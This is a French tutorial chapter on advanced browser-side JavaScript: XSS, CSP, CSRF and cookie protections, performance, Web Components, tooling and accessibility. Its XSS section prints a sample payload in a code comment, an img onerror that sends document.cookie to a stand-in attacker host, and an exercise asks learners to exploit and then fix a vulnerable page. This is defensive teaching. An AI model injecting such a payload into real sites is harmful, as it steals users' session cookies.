# 10 — Côté navigateur, niveau avancé : sécurité, performance, composants, outils

Dernier chapitre « navigateur ». Il regroupe ce qui sépare une page qui **marche** d'une application **sûre, rapide et maintenable**.

## 1. Sécurité : la faille n°1, le XSS
**XSS** (*Cross-Site Scripting*) : un attaquant fait exécuter **son** JavaScript dans **votre** page, avec les droits de l'utilisateur connecté (lire ses données, agir en son nom).

### Comment ça arrive
```js
// DANGEREUX : `commentaire` vient d'un autre utilisateur
liste.innerHTML = `<li>${commentaire}</li>`;
// commentaire = '<img src=x onerror="fetch(`https://pirate.cg/?c=`+document.cookie)">'
```
### Les remèdes
| Règle | Exemple |
|---|---|
| **Texte → `textContent`**, jamais `innerHTML` | `li.textContent = commentaire` |
| Construire par `createElement` / `append` | voir chapitre 07 |
| Si du HTML est **inévitable**, le **nettoyer** avec une bibliothèque éprouvée | DOMPurify, ou l'API `Sanitizer` quand elle est disponible |
| Ne jamais utiliser `eval()`, `new Function()`, `setTimeout("code")`, `document.write` | |
| Valider les URL avant `href`/`src` | refuser `javascript:` |
| **Échapper** côté serveur à l'affichage (les moteurs de gabarits le font par défaut) | |
```js
function urlSure(texte) {
    try {
        const u = new URL(texte, location.origin);
        return ["http:", "https:"].includes(u.protocol) ? u.href : null;
    } catch { return null; }
}
```

## 2. Politique de sécurité de contenu (CSP)
En-tête HTTP **posé par le serveur** qui limite ce que la page peut charger/exécuter :
```
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'
```
Effet : un script injecté en ligne (`<script>…</script>`, `onerror="…"`) est **refusé**. C'est un **filet de sécurité** qui complète (sans remplacer) l'échappement. Ceci implique d'éviter les scripts et gestionnaires **en ligne** dans le HTML : une raison de plus pour `addEventListener`.

## 3. Autres protections à connaître
| Menace | Principe | Défense |
|---|---|---|
| **CSRF** | un autre site déclenche une action avec **vos cookies** | cookie `SameSite=Lax/Strict`, jeton anti-CSRF |
| **Vol de cookie** | script lit `document.cookie` | cookie `HttpOnly` |
| **Clickjacking** | page cachée dans un `<iframe>` | en-tête `X-Frame-Options` ou `frame-ancestors` |
| **Dépendance piégée** | paquet npm compromis | verrouiller les versions, auditer (`npm audit`), peu de dépendances |
| **Contenu mixte** | HTTP dans une page HTTPS | tout en **HTTPS** |
| **Fuite de données** | secrets dans le code client | **aucune clé secrète** dans le JavaScript d'une page : il est lisible par tous |

**Règle absolue** : tout ce qui arrive du navigateur est **non fiable**. Les vérifications importantes (droits, prix, validation) se font **côté serveur**.

## 4. Performance
Mesurer **avant** d'optimiser : onglet **Performance** et **Réseau** des outils développeur, **Lighthouse**.
| Levier | Détail |
|---|---|
| **Moins de JavaScript** | chaque octet doit être téléchargé, analysé, exécuté |
| **Chargement différé** | `type="module"`, `defer`, `import()` dynamique |
| **Fractionnement** | ne charger que le code de la page visitée |
| **Cache** | en-têtes `Cache-Control`, noms de fichiers avec empreinte |
| **Images** | formats modernes, tailles adaptées, `loading="lazy"` |
| **Éviter les longues tâches** | > 50 ms bloque l'interface ; découper ou `Worker` |
| **Éviter les reflows** | grouper les écritures DOM (chapitre 07) |
| **Listes longues** | virtualisation (n'afficher que les lignes visibles) |

```js
// Découper une longue boucle pour laisser respirer l'interface
async function traiterParLots(elements, lot = 200) {
    for (let i = 0; i < elements.length; i += lot) {
        elements.slice(i, i + lot).forEach(traiter);
        await new Promise((r) => setTimeout(r));         // rend la main à la boucle
    }
}
```
```js
console.time("tri");  trier(donnees);  console.timeEnd("tri");
performance.mark("debut"); /* … */ performance.measure("duree", "debut");
```

## 5. Composants réutilisables : les Web Components
Créer **vos propres balises HTML**, sans framework.
```js
class CarteUtilisateur extends HTMLElement {
    static observedAttributes = ["nom"];             // attributs surveillés

    constructor() {
        super();
        this.attachShadow({ mode: "open" });         // DOM + CSS ISOLÉS
    }
    connectedCallback() {                            // ajouté à la page
        this.#afficher();
    }
    disconnectedCallback() {                         // retiré : nettoyer ici (minuteurs, écouteurs)
    }
    attributeChangedCallback() {
        this.#afficher();
    }
    #afficher() {
        this.shadowRoot.replaceChildren();           // vider
        const style = document.createElement("style");
        style.textContent = ".carte { border: 1px solid #ccc; padding: 1rem; border-radius: 8px; }";
        const div = document.createElement("div");
        div.className = "carte";
        div.textContent = `Bonjour, ${this.getAttribute("nom") ?? "inconnu"}`;
        this.shadowRoot.append(style, div);
    }
}
customElements.define("carte-utilisateur", CarteUtilisateur);     // le nom contient obligatoirement un tiret
```
```html
<carte-utilisateur nom="Awa"></carte-utilisateur>
```
Cycle de vie : **constructeur** → **`connectedCallback`** → (changements) → **`disconnectedCallback`**. On retrouvera cette discipline *créer / nettoyer* dans `enable()` / `disable()` des extensions GNOME.

## 6. Frameworks et outils de construction
| Besoin | Outils courants |
|---|---|
| Interface à état | React, Vue, Svelte, Angular |
| Gestion de paquets | **npm** (avec Node.js, **uniquement comme outil de développement**) |
| Empaquetage / serveur de dév | Vite, esbuild, Rollup |
| Typage | **TypeScript** (types vérifiés avant exécution, compilé en JavaScript) |
| Qualité | ESLint (règles), Prettier (format) |
| Tests | Vitest / Jest (unitaires), Playwright (navigateur réel) |

Un framework ne dispense pas de comprendre le DOM : il l'**automatise** (état → affichage).

## 7. Tests et qualité
```js
// somme.test.js (exemple avec Vitest)
import { describe, it, expect } from "vitest";
import { somme } from "./somme.js";
describe("somme", () => {
    it("additionne", () => expect(somme(2, 3)).toBe(5));
    it("accepte zéro argument", () => expect(somme()).toBe(0));
});
```
Séparer la **logique pure** (testable sans navigateur) de la **colle DOM** (fine, difficile à tester). Cette séparation vaut aussi pour GNOME : logique dans un module, interface dans l'extension.

## 8. Outils développeur : le tour complet
| Onglet | Sert à |
|---|---|
| **Éléments** | inspecter/modifier le DOM et le CSS en direct |
| **Console** | essayer du code, lire les erreurs |
| **Sources** | points d'arrêt, pas à pas, observer des variables |
| **Réseau** | chaque requête : statut, en-têtes, durée, corps |
| **Application** | stockage local, cookies, Service Workers |
| **Performance / Mémoire** | profils d'exécution, fuites mémoire |
| **Lighthouse** | audit performance, accessibilité, bonnes pratiques |

Astuces : `debugger;` dans le code = point d'arrêt ; `$0` = élément sélectionné dans l'inspecteur ; `console.table(tableau)` ; `console.group()`.

## 9. Accessibilité (à ne pas oublier)
- Utiliser les **bonnes balises** (`<button>` et non `<div onclick>`) : le clavier et les lecteurs d'écran fonctionnent gratuitement.
- Étiqueter les champs (`<label>`), fournir `alt` aux images.
- Gérer le **focus** quand on ouvre/ferme une fenêtre modale ; tout doit se faire **au clavier**.
- Annoncer les changements dynamiques : `role="alert"` ou `aria-live="polite"`.

## 10. Fuites mémoire : les causes habituelles
| Cause | Remède |
|---|---|
| Écouteurs jamais retirés sur des éléments supprimés | `AbortController`, délégation |
| `setInterval` jamais arrêté | `clearInterval` à la fermeture du composant |
| Références conservées dans des tableaux globaux | `WeakMap`/`WeakRef`, vider |
| Fermetures retenant de gros objets | limiter la portée |

## À retenir
- **XSS** : `textContent` plutôt que `innerHTML` ; CSP en filet ; **jamais** de secrets dans le code client.
- Ce que le navigateur envoie est **non fiable** : le serveur revalide.
- Mesurer avant d'optimiser ; éviter les longues tâches.
- Web Components : **créer** dans `connectedCallback`, **nettoyer** dans `disconnectedCallback`.
- Les outils développeur sont le premier réflexe de débogage.

## Exercices
1. Rends une page vulnérable (commentaires en `innerHTML`), exploite-la avec une image piégée, puis corrige-la.
2. Crée une balise `<compteur-clics>` avec Shadow DOM.
3. Mesure avec l'onglet Performance une boucle de 100 000 insertions DOM, puis avec un `DocumentFragment`.
4. Écris une CSP stricte pour une page de ton choix et corrige ce qui est bloqué.
